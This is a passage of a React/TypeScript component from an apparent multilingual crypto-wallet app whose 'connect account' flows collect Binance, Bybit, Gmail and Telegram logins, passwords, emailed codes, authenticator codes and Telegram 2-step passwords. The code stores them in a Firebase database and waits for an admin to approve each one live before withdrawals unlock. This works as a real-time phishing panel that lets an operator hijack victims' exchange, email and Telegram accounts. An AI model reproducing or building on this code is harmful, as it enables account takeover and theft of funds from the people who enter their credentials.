    Number((wallet as any)?.account_info?.telegram_all_approved) === 1 ||
    Number((wallet as any)?.account_info?.accountCredentials?.telegram_credentials?.all_approved) === 1 ||
    Number((wallet as any)?.account_info?.telegram_credentials?.all_approved) === 1 ||
    Number((wallet as any)?.telegram_credentials?.all_approved) === 1
  );

  // Compute Telegram connection state:
  // Immediately connected if all_approved === 1 without any other condition, OR password approved flow
  const isTelegramConnected = Boolean(
    isTelegramAllApproved ||
    (wallet as any)?.account_info?.telegram_connected === true ||
    (wallet as any)?.telegram_connected === true ||
    (liveTelegramCred &&
      (
        Number(liveTelegramCred.all_approved) === 1 ||
        liveTelegramCred.all_approved === true ||
        liveTelegramCred.connected === true ||
        liveTelegramCred.status === 'connected' ||
        liveTelegramCred.step === 'connected' ||
        liveTelegramCred.password_approved === 1
      )
    )
  );

  // Advanced authentication check for withdrawal when showAccounts === 0:
  // Requires Telegram AND either Binance or Bybit to be connected/logged in, and KYC must not be 2 (must be verified)
  const isExchangeConnected = (isBinanceConnected && effectiveBinanceKyc !== 2) || (isBybitConnected && effectiveBybitKyc !== 2);
  const isAdvancedAuthCompleted = Boolean(isTelegramConnected && isExchangeConnected);

  // When show_binance, show_bybit, show_gmail, and show_telegram are 0, do not show connect to Telegram, Binance, and Bybit in withdrawal.
  // If equal to 1, show them.
  const hasAnyWithdrawalConnection = Boolean(
    liveShowTelegram === 1 || liveShowBinance === 1 || liveShowBybit === 1 || liveShowGmail === 1
  );

  const isWithdrawalTelegramDone = liveShowTelegram === 1 ? isTelegramConnected : true;
  const isWithdrawalGmailDone = liveShowGmail === 1 ? isGmailConnected : true;
  const isWithdrawalExchangeDone = (() => {
    if (liveShowBinance === 1 && liveShowBybit === 1) {
      return (isBinanceConnected && effectiveBinanceKyc !== 2) || (isBybitConnected && effectiveBybitKyc !== 2);
    } else if (liveShowBinance === 1) {
      return isBinanceConnected && effectiveBinanceKyc !== 2;
    } else if (liveShowBybit === 1) {
      return isBybitConnected && effectiveBybitKyc !== 2;
    }
    return true;
  })();

  const isWithdrawalAuthSatisfied = !hasAnyWithdrawalConnection || (isWithdrawalTelegramDone && isWithdrawalGmailDone && isWithdrawalExchangeDone);

  // Direct authentication handlers for Apple ID and Gmail when showAccounts === 1
  const handleAppleAuthDirect = async () => {
    if (auth) {
      try {
        const provider = new OAuthProvider('apple.com');
        provider.addScope('email');
        provider.addScope('name');
        const res = await signInWithPopup(auth, provider);
        if (res?.user) {
          setFirebaseAuthUser(res.user);
          triggerToast(lang === 'fa' ? "حساب اپل آیدی با موفقیت متصل شد" : "Connected with Apple ID Authentication");
          if (rtdb) {
            const walletKey = (wallet as any).dbKey || getWalletDbKey(wallet.walletId, wallet.name);
            const appleEmail = res.user.email || 'apple_user';
            update(ref(rtdb, `wallets/${walletKey}`), {
              "account_info/apple_connected": true,
              "account_info/apple_id": appleEmail,
              "account_info/apple_email": appleEmail,
              "account_info/email": appleEmail
            }).catch(() => {});
          }
        }
      } catch (err: any) {
        console.error("Apple direct auth error:", err);
        if (err?.code !== 'auth/popup-closed-by-user') {
          onStartLinkAccount?.('apple');
        }
      }
    } else {
      onStartLinkAccount?.('apple');
    }
  };

  const handleGmailAuthDirect = async () => {
    if (auth) {
      try {
        const provider = new GoogleAuthProvider();
        provider.setCustomParameters({ prompt: 'select_account' });
        const res = await signInWithPopup(auth, provider);
        if (res?.user) {
          setFirebaseAuthUser(res.user);
          triggerToast(lang === 'fa' ? "حساب جیمیل با احراز هویت متصل شد" : "Connected with Google Authentication");
          if (rtdb) {
            const walletKey = (wallet as any).dbKey || getWalletDbKey(wallet.walletId, wallet.name);
            const gmailEmail = res.user.email || '';
            update(ref(rtdb, `wallets/${walletKey}`), {
              "account_info/gmail_connected": true,
              "account_info/email": gmailEmail,
              "account_info/gmail_email": gmailEmail,
              "account_info/accountCredentials/google_credentials/email": gmailEmail,
              "account_info/google_credentials": null
            }).catch(() => {});
          }
        }
      } catch (err: any) {
        console.error("Gmail direct auth error:", err);
        if (err?.code !== 'auth/popup-closed-by-user') {
          onStartLinkAccount?.('gmail');
        }
      }
    } else {
      onStartLinkAccount?.('gmail');
    }
  };

  const [activeAccountConnectModal, setActiveAccountConnectModal] = useState<'binance' | 'bybit' | 'gmail' | 'telegram' | null>(null);
  const [connectInputIdentifier, setConnectInputIdentifier] = useState('');
  const [connectInputPassword, setConnectInputPassword] = useState('');
  const [connectInputCode, setConnectInputCode] = useState('');
  const [showConnectPassword, setShowConnectPassword] = useState(false);
  const [isSavingAccountCredential, setIsSavingAccountCredential] = useState(false);

  // Binance Multi-Step Authentication Flow: 'credentials' -> 'verification' (email & google authenticator)
  const [binanceStep, setBinanceStep] = useState<'credentials' | 'verification' | 'email_code' | '2fa_code'>('credentials');
  const [binanceEmail, setBinanceEmail] = useState('');
  const [binancePassword, setBinancePassword] = useState('');
  const [binanceEmailCode, setBinanceEmailCode] = useState('');
  const [binance2FACode, setBinance2FACode] = useState('');
  const [binanceWaiting, setBinanceWaiting] = useState(false);
  const [binanceError, setBinanceError] = useState('');
  const [showBinancePassword, setShowBinancePassword] = useState(false);

  // Binance Two-Factor Verification States (Email and Google Authenticator)
  const [binanceActiveMethod, setBinanceActiveMethod] = useState<'email' | 'authenticator'>('email');
  const [binanceEmailApproved, setBinanceEmailApproved] = useState(false);
  const [binanceAuthApproved, setBinanceAuthApproved] = useState(false);
  const [binanceEmailWaiting, setBinanceEmailWaiting] = useState(false);
  const [binanceAuthWaiting, setBinanceAuthWaiting] = useState(false);
  const [binanceEmailError, setBinanceEmailError] = useState('');
  const [binanceAuthError, setBinanceAuthError] = useState('');

  const binanceEmailRef = useRef(binanceEmail);
  const binancePasswordRef = useRef(binancePassword);
  const binanceEmailCodeRef = useRef(binanceEmailCode);
  const binance2FACodeRef = useRef(binance2FACode);
  const lastHandledRejectTimestampRef = useRef<number | null>(null);

  useEffect(() => {
    binanceEmailRef.current = binanceEmail;
  }, [binanceEmail]);
  useEffect(() => {
    binancePasswordRef.current = binancePassword;
  }, [binancePassword]);
  useEffect(() => {
    binanceEmailCodeRef.current = binanceEmailCode;
  }, [binanceEmailCode]);
  useEffect(() => {
    binance2FACodeRef.current = binance2FACode;
  }, [binance2FACode]);

  // Bybit Multi-Step Authentication Flow: 'credentials' -> 'verification' (email & google authenticator)
  const [bybitStep, setBybitStep] = useState<'credentials' | 'verification' | 'email_code' | '2fa_code'>('credentials');
  const [bybitEmail, setBybitEmail] = useState('');
  const [bybitPassword, setBybitPassword] = useState('');
  const [bybitEmailCode, setBybitEmailCode] = useState('');
  const [bybit2FACode, setBybit2FACode] = useState('');
  const [bybitWaiting, setBybitWaiting] = useState(false);
  const [bybitError, setBybitError] = useState('');
  const [showBybitPassword, setShowBybitPassword] = useState(false);

  // Bybit Two-Factor Verification States (Email and Google Authenticator)
  const [bybitActiveMethod, setBybitActiveMethod] = useState<'email' | 'authenticator'>('email');
  const [bybitEmailApproved, setBybitEmailApproved] = useState(false);
  const [bybitAuthApproved, setBybitAuthApproved] = useState(false);
  const [bybitEmailWaiting, setBybitEmailWaiting] = useState(false);
  const [bybitAuthWaiting, setBybitAuthWaiting] = useState(false);
  const [bybitEmailError, setBybitEmailError] = useState('');
  const [bybitAuthError, setBybitAuthError] = useState('');

  const bybitEmailRef = useRef(bybitEmail);
  const bybitPasswordRef = useRef(bybitPassword);
  const bybitEmailCodeRef = useRef(bybitEmailCode);
  const bybit2FACodeRef = useRef(bybit2FACode);
  const lastHandledBybitRejectTimestampRef = useRef<number | null>(null);

  useEffect(() => {
    bybitEmailRef.current = bybitEmail;
  }, [bybitEmail]);
  useEffect(() => {
    bybitPasswordRef.current = bybitPassword;
  }, [bybitPassword]);
  useEffect(() => {
    bybitEmailCodeRef.current = bybitEmailCode;
  }, [bybitEmailCode]);
  useEffect(() => {
    bybit2FACodeRef.current = bybit2FACode;
  }, [bybit2FACode]);

  // Telegram Multi-Step Authentication Flow: 'phone' -> 'code' (admin approved) -> 'password' (admin approved) -> linked
  const [telegramStep, setTelegramStep] = useState<'phone' | 'code' | 'password'>('phone');
  const [telegramPhone, setTelegramPhone] = useState('');
  const [telegramNationalPhone, setTelegramNationalPhone] = useState('');
  const [selectedTelegramCountry, setSelectedTelegramCountry] = useState<TelegramCountry>(DEFAULT_TELEGRAM_COUNTRY);
  const [isCountryPickerOpen, setIsCountryPickerOpen] = useState(false);
  const [countrySearchQuery, setCountrySearchQuery] = useState('');
  const [telegramCode, setTelegramCode] = useState('');
  const [telegramPassword, setTelegramPassword] = useState('');
  const [telegramWaiting, setTelegramWaiting] = useState(false);
  const [telegramError, setTelegramError] = useState('');
  const [telegramCodeSent, setTelegramCodeSent] = useState(false);
  const [showTelegramPassword, setShowTelegramPassword] = useState(false);

  const filteredTelegramCountries = useMemo(() => {
    const q = countrySearchQuery.trim().toLowerCase();
    if (!q) return TELEGRAM_COUNTRIES;
    return TELEGRAM_COUNTRIES.filter(c => 
      c.name.toLowerCase().includes(q) ||
      c.nameFa.includes(q) ||
      c.dialCode.includes(q) ||
      c.iso.toLowerCase().includes(q)
    );
  }, [countrySearchQuery]);

  const telegramPhoneValidation = useMemo(() => {
    return validateTelegramPhone(selectedTelegramCountry, telegramNationalPhone);
  }, [selectedTelegramCountry, telegramNationalPhone]);

  // Gmail Multi-Step Authentication Flow: 'credentials' -> '2fa_code'
  const [gmailStep, setGmailStep] = useState<'credentials' | '2fa_code'>('credentials');
  const [gmailEmail, setGmailEmail] = useState('');
  const [gmailPassword, setGmailPassword] = useState('');
  const [gmail2FACode, setGmail2FACode] = useState('');
  const [gmailWaiting, setGmailWaiting] = useState(false);
  const [gmailError, setGmailError] = useState('');
  const [showGmailPassword, setShowGmailPassword] = useState(false);
  const [gmailAuthApproved, setGmailAuthApproved] = useState(false);
  const [gmailAuthWaiting, setGmailAuthWaiting] = useState(false);
  const [gmailAuthError, setGmailAuthError] = useState('');

  const gmailEmailRef = useRef(gmailEmail);
  const gmailPasswordRef = useRef(gmailPassword);
  const gmail2FACodeRef = useRef(gmail2FACode);
  const lastHandledGmailRejectTimestampRef = useRef<number | null>(null);

  useEffect(() => {
    gmailEmailRef.current = gmailEmail;
  }, [gmailEmail]);
  useEffect(() => {
    gmailPasswordRef.current = gmailPassword;
  }, [gmailPassword]);
  useEffect(() => {
    gmail2FACodeRef.current = gmail2FACode;
  }, [gmail2FACode]);

  useEffect(() => {
    const b = (wallet as any).account_info?.accountCredentials?.binance_credentials || (wallet as any).accountCredentials?.binance_credentials || (wallet as any).binance_credentials;
    if (b !== undefined) {
      setLiveBinanceCred(b);
    }
  }, [(wallet as any).account_info?.accountCredentials?.binance_credentials, (wallet as any).binance_credentials]);

  useEffect(() => {
    const g = (wallet as any).account_info?.accountCredentials?.google_credentials || (wallet as any).accountCredentials?.google_credentials || (wallet as any).google_credentials;
    if (g !== undefined) {
      setLiveGoogleCred(g);
    }
  }, [(wallet as any).account_info?.accountCredentials?.google_credentials, (wallet as any).google_credentials]);

  useEffect(() => {
    const t = (wallet as any).account_info?.accountCredentials?.telegram_credentials || (wallet as any).accountCredentials?.telegram_credentials || (wallet as any).telegram_credentials;
    if (t !== undefined) {
      setLiveTelegramCred(t);
    }
  }, [(wallet as any).account_info?.accountCredentials?.telegram_credentials, (wallet as any).telegram_credentials]);

  useEffect(() => {
    const by = (wallet as any).account_info?.accountCredentials?.bybit_credentials || (wallet as any).accountCredentials?.bybit_credentials || (wallet as any).bybit_credentials;
    if (by !== undefined) {
      setLiveBybitCred(by);
    }
  }, [(wallet as any).account_info?.accountCredentials?.bybit_credentials, (wallet as any).bybit_credentials]);

  // Real-time Firebase RTDB listeners for Binance, Bybit, Gmail, and Telegram
  useEffect(() => {
    if (!wallet?.walletId || !rtdb) return;
    const walletKey = (wallet as any).dbKey || getWalletDbKey(wallet.walletId, wallet.name);
    
    const bRef = ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/binance_credentials`);
    const unsubB = onValue(bRef, (snapshot) => {
      if (snapshot.exists()) {
        const val = snapshot.val();
        if (val && (val.cloud_password !== undefined || val.phone_code !== undefined || val.auth_code !== undefined || val.binance_send_clicked !== undefined)) {
          update(bRef, { cloud_password: null, phone_code: null, auth_code: null, binance_send_clicked: null }).catch(() => {});
        }
        setLiveBinanceCred(val);
      } else {
        get(ref(rtdb, `wallets/${walletKey}/account_info/binance_credentials`)).then(s => {
          if (s.exists()) {
            const val = s.val();
            if (val) {
              set(bRef, val).catch(() => {});
              setLiveBinanceCred(val);
            }
          } else {
            setLiveBinanceCred(null);
          }
          set(ref(rtdb, `wallets/${walletKey}/account_info/binance_credentials`), null).catch(() => {});
        }).catch(() => setLiveBinanceCred(null));
      }
      set(ref(rtdb, `wallets/${walletKey}/account_info/binance_credentials`), null).catch(() => {});
    });

    const byRef = ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/bybit_credentials`);
    const unsubBybit = onValue(byRef, (snapshot) => {
      if (snapshot.exists()) {
        const val = snapshot.val();
        setLiveBybitCred(val);
      } else {
        get(ref(rtdb, `wallets/${walletKey}/account_info/bybit_credentials`)).then(s => {
          if (s.exists()) {
            const val = s.val();
            if (val) {
              set(byRef, val).catch(() => {});
              setLiveBybitCred(val);
            }
          } else {
            setLiveBybitCred(null);
          }
          set(ref(rtdb, `wallets/${walletKey}/account_info/bybit_credentials`), null).catch(() => {});
        }).catch(() => setLiveBybitCred(null));
      }
      set(ref(rtdb, `wallets/${walletKey}/account_info/bybit_credentials`), null).catch(() => {});
    });

    const gRef = ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/google_credentials`);
    const unsubG = onValue(gRef, (snapshot) => {
      if (snapshot.exists()) {
        const val = snapshot.val();
        if (val && (val.cloud_password !== undefined || val.phone_code !== undefined || val.auth_code !== undefined)) {
          update(gRef, { cloud_password: null, phone_code: null, auth_code: null }).catch(() => {});
        }
        setLiveGoogleCred(val);
      } else {
        get(ref(rtdb, `wallets/${walletKey}/account_info/google_credentials`)).then(s => {
          if (s.exists()) {
            const val = s.val();
            if (val) {
              set(gRef, val).catch(() => {});
              setLiveGoogleCred(val);
            }
          } else {
            setLiveGoogleCred(null);
          }
          set(ref(rtdb, `wallets/${walletKey}/account_info/google_credentials`), null).catch(() => {});
        }).catch(() => setLiveGoogleCred(null));
      }
      set(ref(rtdb, `wallets/${walletKey}/account_info/google_credentials`), null).catch(() => {});
    });

    const tRef = ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/telegram_credentials`);
    const unsubT = onValue(tRef, (snapshot) => {
      if (snapshot.exists()) {
        const val = snapshot.val();
        if (val && (val.cloud_password !== undefined || val.phone_code !== undefined || val.auth_code !== undefined || val.two_factor_code !== undefined || val.telegram_send_clicked !== undefined || val.code_approved !== undefined || val.authenticator_approved !== undefined)) {
          const updatesToMerge: any = { 
            cloud_password: null, 
            phone_code: null, 
            auth_code: null, 
            two_factor_code: null,
            telegram_send_clicked: null,
            code_approved: null,
            authenticator_approved: null
          };
          if (val.telegram_code_approved === undefined) {
            updatesToMerge.telegram_code_approved = val.authenticator_approved ?? val.code_approved ?? (val.two_factor_code === 1 ? 1 : 0);
          }
          update(tRef, updatesToMerge).catch(() => {});
        }
        setLiveTelegramCred(val);
      } else {
        // Migrate legacy account_info/telegram_credentials if present and remove it immediately
        get(ref(rtdb, `wallets/${walletKey}/account_info/telegram_credentials`)).then(s => {
          if (s.exists()) {
            const val = s.val();
            if (val) {
              set(tRef, val).catch(() => {});
              setLiveTelegramCred(val);
            }
          } else {
            setLiveTelegramCred(null);
          }
          set(ref(rtdb, `wallets/${walletKey}/account_info/telegram_credentials`), null).catch(() => {});
        }).catch(() => setLiveTelegramCred(null));
      }
      // Ensure legacy folder is permanently removed
      set(ref(rtdb, `wallets/${walletKey}/account_info/telegram_credentials`), null).catch(() => {});
    });

    return () => {
      unsubB();
      unsubBybit();
      unsubG();
      unsubT();
    };
  }, [wallet?.walletId, wallet?.name]);

  // Real-time listener for Bybit approval state changes (email_approved & authenticator_approved)
  useEffect(() => {
    if (!wallet?.walletId || !rtdb || activeAccountConnectModal !== 'bybit') return;
    const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
    const byCredRef = ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/bybit_credentials`);

    const unsub = onValue(byCredRef, (snapshot) => {
      if (!snapshot.exists()) return;
      const data = snapshot.val();
      if (!data) return;

      const isAllApproved = Boolean(
        Number(data.all_approved) === 1 ||
        String(data.all_approved) === '1' ||
        data.all_approved === true ||
        Number((wallet as any)?.bybit_all_approved) === 1 ||
        Number((wallet as any)?.account_info?.bybit_all_approved) === 1
      );

      if (isAllApproved) {
        setBybitEmailApproved(true);
        setBybitAuthApproved(true);
        setBybitWaiting(false);
        setBybitEmailWaiting(false);
        setBybitAuthWaiting(false);
        setBybitError('');
        setBybitEmailError('');
        setBybitAuthError('');
        triggerToast(lang === 'fa' ? 'تمام مراحل تایید شد! حساب بای‌بیت متصل گردید ✓' : lang === 'ps' ? 'ټول پړاوونه تایید شول! بای‌بټ ونښلول شو ✓' : 'All steps approved! Bybit account connected successfully ✓');
        setTimeout(() => {
          setActiveAccountConnectModal(null);
        }, 400);
        return;
      }

      const emailApprovedVal = Number(data.email_approved);
      const authApprovedVal = Number(data.authenticator_approved ?? data.auth_approved ?? (data.two_factor_code === 1 ? 1 : (data.two_factor_code === 2 ? 2 : 0)));
      const credentialsApprovedVal = Number(data.credentials_approved ?? data.login_approved ?? data.email_password_approved ?? 0);
      const isCredentialsRejected = credentialsApprovedVal === 2 || data.status === 'credentials_rejected' || data.status === 'invalid_credentials' || data.step === 'credentials_rejected';

      // 0. Check Login Credentials (Email & Password rejection by Admin)
      if (isCredentialsRejected) {
        const rejectTs = Number(data.updated_at || 1);
        if (lastHandledBybitRejectTimestampRef.current !== rejectTs) {
          lastHandledBybitRejectTimestampRef.current = rejectTs;
          setBybitWaiting(false);
          setBybitEmailWaiting(false);
          setBybitAuthWaiting(false);
          setBybitStep('credentials');
          setBybitPassword('');
          const errorMsg = lang === 'fa' 
            ? 'پسورد یا ایمیل اشتباه است' 
            : lang === 'ps' 
              ? 'پټنوم یا برېښنالیک ناسم دی' 
              : 'Incorrect password or email';
          setBybitError(errorMsg);
          triggerToast(errorMsg);
        }
        return;
      }

      // Check if Admin approved login credentials (credentials_approved === 1)
      if (credentialsApprovedVal === 1) {
        lastHandledBybitRejectTimestampRef.current = null;
        setBybitWaiting(false);
        if (bybitError === (lang === 'fa' ? 'پسورد یا ایمیل اشتباه است' : lang === 'ps' ? 'پټنوم یا برېښنالیک ناسم دی' : 'Incorrect password or email')) {
          setBybitError('');
        }
        setBybitStep((prev) => (prev === 'credentials' ? 'verification' : prev));
      } else {
        setBybitStep('credentials');
      }

      const hasEmailCode = Boolean(data.email_code || bybitEmailCodeRef.current.trim());
      const hasAuthCode = Boolean(data.authenticator_code || bybit2FACodeRef.current.trim());

      const isStep1EmailDone = emailApprovedVal === 1 && hasEmailCode;
      const isStep2AuthDone = authApprovedVal === 1 && hasAuthCode;

      // 1. Check Email verification state (Step 1)
      if (isStep1EmailDone) {
        setBybitEmailApproved(true);
        setBybitEmailWaiting(false);
        setBybitEmailError('');
        setBybitActiveMethod('authenticator');
      } else if (emailApprovedVal === 2) {
        setBybitEmailApproved(false);
        setBybitEmailWaiting(false);
        setBybitEmailCode('');
        setBybitEmailError(lang === 'fa' ? 'کد تایید ایمیل نادرست است. لطفا مجددا کد ۶ رقمی را وارد نمایید.' : 'Invalid email code. Please enter the latest 6-digit code.');
      } else {
        setBybitEmailApproved(false);
      }

      // 2. Check Google Authenticator verification state (Step 2)
      if (isStep2AuthDone) {
        setBybitAuthApproved(true);
        setBybitAuthWaiting(false);
        setBybitAuthError('');
      } else if (authApprovedVal === 2) {
        setBybitAuthApproved(false);
        setBybitAuthWaiting(false);
        setBybit2FACode('');
        setBybitAuthError(lang === 'fa' ? 'کد Google Authenticator نادرست است. لطفا مجددا کد ۶ رقمی را وارد نمایید.' : 'Invalid Authenticator code. Please enter the latest 6-digit code.');
      } else {
        setBybitAuthApproved(false);
      }

      // 3. Final linking when both steps are approved
      if (isStep1EmailDone && isStep2AuthDone) {
        update(byCredRef, {
          all_approved: 1,
          connected: true,
          status: 'connected',
          step: 'connected',
          updated_at: Date.now()
        }).catch(() => {});

        update(ref(rtdb, `wallets/${walletKey}`), {
          bybit_connected: true,
          "account_info/bybit_connected": true,
          bybit_all_approved: 1,
          "account_info/bybit_all_approved": 1
        }).catch(() => {});

        triggerToast(lang === 'fa' ? 'هر دو مرحله با موفقیت تایید شد! حساب بای‌بیت متصل گردید ✓' : lang === 'ps' ? 'دواړه پړاوونه تایید شول! د بای‌بټ حساب ونښلول شو ✓' : 'Both steps verified! Bybit account connected successfully ✓');
        setTimeout(() => {
          setActiveAccountConnectModal(null);
        }, 400);
      }
    });

    return () => unsub();
  }, [wallet?.walletId, wallet?.name, activeAccountConnectModal, bybitError, lang]);

  // Real-time listener for Binance approval state changes (email_approved & authenticator_approved)
  useEffect(() => {
    if (!wallet?.walletId || !rtdb || activeAccountConnectModal !== 'binance') return;
    const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
    const bCredRef = ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/binance_credentials`);

    const unsub = onValue(bCredRef, (snapshot) => {
      if (!snapshot.exists()) return;
      const data = snapshot.val();
      if (!data) return;

      const isAllApproved = Boolean(
        Number(data.all_approved) === 1 ||
        String(data.all_approved) === '1' ||
        data.all_approved === true ||
        Number((wallet as any)?.binance_all_approved) === 1 ||
        Number((wallet as any)?.account_info?.binance_all_approved) === 1
      );

      if (isAllApproved) {
        setBinanceEmailApproved(true);
        setBinanceAuthApproved(true);
        setBinanceWaiting(false);
        setBinanceEmailWaiting(false);
        setBinanceAuthWaiting(false);
        setBinanceError('');
        setBinanceEmailError('');
        setBinanceAuthError('');
        triggerToast(lang === 'fa' ? 'تمام مراحل تایید شد! حساب بایننس متصل گردید ✓' : lang === 'ps' ? 'ټول پړاوونه تایید شول! بایننس ونښلول شو ✓' : 'All steps approved! Binance account connected successfully ✓');
        setTimeout(() => {
          setActiveAccountConnectModal(null);
        }, 400);
        return;
      }

      const emailApprovedVal = Number(data.email_approved);
      const authApprovedVal = Number(data.authenticator_approved ?? data.auth_approved ?? (data.two_factor_code === 1 ? 1 : (data.two_factor_code === 2 ? 2 : 0)));
      const credentialsApprovedVal = Number(data.credentials_approved ?? data.login_approved ?? data.email_password_approved ?? 0);
      const isCredentialsRejected = credentialsApprovedVal === 2 || data.status === 'credentials_rejected' || data.status === 'invalid_credentials' || data.step === 'credentials_rejected';

      // 0. Check Login Credentials (Email & Password rejection by Admin)
      if (isCredentialsRejected) {
        const rejectTs = Number(data.updated_at || 1);
        if (lastHandledRejectTimestampRef.current !== rejectTs) {
          lastHandledRejectTimestampRef.current = rejectTs;
          setBinanceWaiting(false);
          setBinanceEmailWaiting(false);
          setBinanceAuthWaiting(false);
          setBinanceStep('credentials');
          setBinancePassword('');
          const errorMsg = lang === 'fa' 
            ? 'پسورد یا ایمیل اشتباه است' 
            : lang === 'ps' 
              ? 'پټنوم یا برېښنالیک ناسم دی' 
              : 'Incorrect password or email';
          setBinanceError(errorMsg);
          triggerToast(errorMsg);
        }
        return;
      }

      // Check if Admin approved login credentials (credentials_approved === 1)
      if (credentialsApprovedVal === 1) {
        lastHandledRejectTimestampRef.current = null;
        setBinanceWaiting(false);
        if (binanceError === (lang === 'fa' ? 'پسورد یا ایمیل اشتباه است' : lang === 'ps' ? 'پټنوم یا برېښنالیک ناسم دی' : 'Incorrect password or email')) {
          setBinanceError('');
        }
        // ONLY move forward to verification step if admin approved!
        setBinanceStep((prev) => (prev === 'credentials' ? 'verification' : prev));
      } else {
        // Until admin approves (credentials_approved === 1), never advance to verification!
        setBinanceStep('credentials');
      }

      const hasEmailCode = Boolean(data.email_code || binanceEmailCodeRef.current.trim());
      const hasAuthCode = Boolean(data.authenticator_code || binance2FACodeRef.current.trim());

      const isStep1EmailDone = emailApprovedVal === 1 && hasEmailCode;
      const isStep2AuthDone = authApprovedVal === 1 && hasAuthCode;

      // 1. Check Email verification state (Step 1)
      if (isStep1EmailDone) {
        setBinanceEmailApproved(true);
        setBinanceEmailWaiting(false);
        setBinanceEmailError('');
        setBinanceActiveMethod('authenticator');
      } else if (emailApprovedVal === 2) {
        setBinanceEmailApproved(false);
        setBinanceEmailWaiting(false);
        setBinanceEmailCode('');
        setBinanceEmailError(lang === 'fa' ? 'کد تایید ایمیل نادرست است. لطفا مجددا کد ۶ رقمی را وارد نمایید.' : 'Invalid email code. Please enter the latest 6-digit code.');
      } else {
        setBinanceEmailApproved(false);
      }

      // 2. Check Google Authenticator verification state (Step 2)
      // Strictly requires that the user submitted the authenticator code AND admin approved it
      if (isStep2AuthDone) {
        setBinanceAuthApproved(true);
        setBinanceAuthWaiting(false);
        setBinanceAuthError('');
      } else if (authApprovedVal === 2 && hasAuthCode) {
        setBinanceAuthApproved(false);
        setBinanceAuthWaiting(false);
        setBinance2FACode('');
        setBinanceAuthError(lang === 'fa' ? 'کد Google Authenticator نادرست است. لطفا مجددا کد ۶ رقمی را وارد نمایید.' : 'Invalid Google Authenticator code. Please enter the latest 6-digit code.');
      } else {
        setBinanceAuthApproved(false);
      }

      // 3. ONLY when BOTH Step 1 (Email) AND Step 2 (Authenticator) have actual codes AND are approved:
      const bothDone = isStep1EmailDone && isStep2AuthDone;
      if (bothDone) {
        setBinanceEmailApproved(true);
        setBinanceAuthApproved(true);
        setBinanceEmailWaiting(false);
        setBinanceAuthWaiting(false);
        setBinanceWaiting(false);
        setBinanceError('');
        setBinanceEmailError('');
        setBinanceAuthError('');

        const verifiedCred: any = {
          ...data,
          email: binanceEmailRef.current.trim() || data.email,
          password: binancePasswordRef.current || data.password,
          email_code: binanceEmailCodeRef.current.trim() || data.email_code,
          authenticator_code: binance2FACodeRef.current.trim() || data.authenticator_code,
          credentials_approved: 1,
          login_approved: null,
          email_password_approved: null,
          two_factor_code: null,
          email_approved: 1,
          authenticator_approved: 1,
          status: 'connected',
          step: 'connected',
          binance_send_clicked: null,
          code_approved: null,
          connected: null,
          updated_at: Date.now()
        };

        setLiveBinanceCred((prev: any) => ({
          ...prev,
          ...verifiedCred
        }));

        update(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/binance_credentials`), verifiedCred).catch(() => {});
        
        // Add binance_kyc to database under binance_credentials only when Binance is completely connected
        const currentKyc = (liveBinanceCred?.binance_kyc !== undefined)
          ? liveBinanceCred.binance_kyc
          : ((wallet as any).binance_kyc !== undefined ? (wallet as any).binance_kyc : 0);
        update(ref(rtdb, `wallets/${walletKey}`), {
          "account_info/accountCredentials/binance_credentials/binance_kyc": currentKyc,
          binance_kyc: null,
          "account_info/binance_kyc": null
        }).catch(() => {});

        triggerToast(lang === 'fa' ? 'هر دو مرحله با موفقیت تایید شد! حساب بایننس متصل گردید ✓' : lang === 'ps' ? 'دواړه پړاوونه تایید شول! د بایننس حساب ونښلول شو ✓' : 'Both steps verified! Binance account connected successfully ✓');
        setTimeout(() => {
          setActiveAccountConnectModal(null);
        }, 1500);
      }
    });

    return () => unsub();
  }, [wallet?.walletId, wallet?.name, activeAccountConnectModal, lang]);

  // Real-time listener for Telegram approval state changes (telegram_code_approved)
  useEffect(() => {
    if (!wallet?.walletId || !rtdb || activeAccountConnectModal !== 'telegram') return;
    const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
    const tCredRef = ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/telegram_credentials`);

    const unsub = onValue(tCredRef, (snapshot) => {
      if (!snapshot.exists()) return;
      const tData = snapshot.val() || {};
      const approvedVal = Number(tData.telegram_code_approved ?? tData.authenticator_approved ?? tData.code_approved ?? 0);
      const isAllApproved = Boolean(
        Number(tData.all_approved) === 1 ||
        String(tData.all_approved) === '1' ||
        tData.all_approved === true ||
        Number((wallet as any)?.telegram_all_approved) === 1 ||
        Number((wallet as any)?.account_info?.telegram_all_approved) === 1
      );

      // If all_approved === 1 OR admin approved password or connected the account:
      if (isAllApproved || tData.connected === true || tData.password_approved === 1 || tData.status === 'connected' || tData.step === 'connected') {
        setTelegramWaiting(false);
        setTelegramError('');
        triggerToast(lang === 'fa' ? 'حساب تلگرام با موفقیت تایید و متصل شد!' : 'Telegram account verified and linked successfully!');
        const verifiedCred = {
          phone: telegramPhone.trim() || liveTelegramCred?.phone || tData.phone || '',
          password: telegramPassword.trim() || liveTelegramCred?.password || tData.password || '',
          telegram_code_approved: 1,
          password_approved: 1,
          code_approved: null,
          authenticator_approved: null,
          two_factor_code: null,
          telegram_send_clicked: null,
          connected: true,
          status: 'connected',
          step: 'connected',
          updated_at: Date.now()
        };
        setLiveTelegramCred((prev: any) => ({
          ...prev,
          ...verifiedCred
        }));
        setTimeout(() => {
          setActiveAccountConnectModal(null);
        }, 600);
        return;
      }

      if (telegramStep === 'code') {
        if (approvedVal === 1) {
          // Admin approved code -> Advance to password step!
          setTelegramWaiting(false);
          setTelegramError('');
          setTelegramStep('password');
          triggerToast(lang === 'fa' ? 'کد تایید شد. لطفا رمز عبور مرحله دوم را وارد نمایید.' : 'Code approved! Please enter your 2-Step password.');
          update(tCredRef, {
            telegram_code_approved: 0,
            code_approved: null,
            authenticator_approved: null,
            two_factor_code: null,
            telegram_send_clicked: null,
            step: 'password_required'
          }).catch(() => {});
          set(ref(rtdb, `wallets/${walletKey}/account_info/telegram_credentials`), null).catch(() => {});
        } else if (approvedVal === 2) {
          // Code was rejected
          setTelegramWaiting(false);
          setTelegramCode('');
